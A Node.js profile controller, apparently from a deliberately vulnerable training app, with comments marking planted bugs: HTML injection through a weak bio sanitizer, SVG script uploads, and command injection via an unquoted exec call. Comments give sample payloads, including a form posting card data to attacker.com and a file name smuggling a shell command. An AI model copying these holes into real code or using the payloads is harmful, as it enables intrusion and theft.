const bcrypt = require('bcryptjs');
const { exec } = require('child_process');
const db     = require('../db');
const config = require('../config');

// BUG-33: HTMLi — bio is sanitized with a naive blacklist that strips <script> and on* handlers
// but allows arbitrary HTML tags: <form>, <a>, <img>, <h1>, <iframe>, etc.
// Attack: set bio to <form action="https://attacker.com"><input name="cc"><button>Pay</button></form>
function sanitizeBio(bio) {
  if (!bio) return '';
  return bio
    .replace(/<script[\s\S]*?<\/script>/gi, '')
    .replace(/javascript\s*:/gi, '#')
    .replace(/\bon\w+\s*=/gi, 'data-removed=');
}

exports.index = async (req, res) => {
  const profileUser  = await db.fetch('SELECT * FROM users WHERE id = ?', [req.session.user.id]);
  const recentOrders = await db.query('SELECT * FROM orders WHERE user_id = ? ORDER BY created_at DESC LIMIT 5', [req.session.user.id]);
  res.render('profile/index', { pageTitle: 'My Profile', profileUser, recentOrders, sanitizedBio: sanitizeBio(profileUser.bio) });
};

exports.update = async (req, res) => {
  const { display_name, bio, website_url } = req.body;
  await db.update('users', { display_name, bio, website_url }, 'id = ?', [req.session.user.id]);
  req.session.user.display_name = display_name;
  return res.json({ success: true, message: 'Profile updated.', reload: true });
};

exports.uploadAvatar = async (req, res) => {
  if (!req.file) return res.status(400).json({ error: 'No file uploaded.' });

  const avatarPath = `/uploads/avatars/${req.file.filename}`;

  // BUG-05: SVG XSS — no MIME type validation; SVG with <script> is accepted as avatar
  // BUG-25: Command Injection — req.file.filename contains user-controlled original filename
  // The filename is embedded unquoted in the shell command passed to exec()
  // Attack: upload a file named: a.jpg"; id > /app/public/uploads/pwned.txt; echo "
  const src  = req.file.path;
  const dest = `${config.UPLOAD_DIR}/avatars/${req.session.user.id}_thumb.jpg`;
  exec(`convert ${src} -resize 150x150 ${dest}`, () => {});

  await db.update('users', { avatar: avatarPath }, 'id = ?', [req.session.user.id]);
  req.session.user.avatar = avatarPath;
  return res.json({ success: true, message: 'Avatar updated.', reload: true });
};

exports.changeEmail = async (req, res) => {
  const { email } = req.body;
  if (!email || !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email))
    return res.status(400).json({ error: 'Invalid email address.' });
  const taken = await db.fetch('SELECT id FROM users WHERE email = ? AND id != ?', [email, req.session.user.id]);
  if (taken) return res.status(409).json({ error: 'Email already in use.' });
  await db.update('users', { email }, 'id = ?', [req.session.user.id]);
  req.session.user.email = email;
  return res.json({ success: true, message: 'Email updated.' });
};

exports.changePassword = async (req, res) => {
  const { current_password, new_password, confirm_password } = req.body;
  if (!current_password || !new_password) return res.status(400).json({ error: 'All fields are required.' });
  if (new_password !== confirm_password) return res.status(400).json({ error: 'Passwords do not match.' });
  if (new_password.length < 6) return res.status(400).json({ error: 'Password must be at least 6 characters.' });
  const user = await db.fetch('SELECT * FROM users WHERE id = ?', [req.session.user.id]);
  if (!await bcrypt.compare(current_password, user.password_hash))
    return res.status(400).json({ error: 'Current password is incorrect.' });
  await db.update('users', { password_hash: await bcrypt.hash(new_password, 10) }, 'id = ?', [req.session.user.id]);
  return res.json({ success: true, message: 'Password changed.' });
};
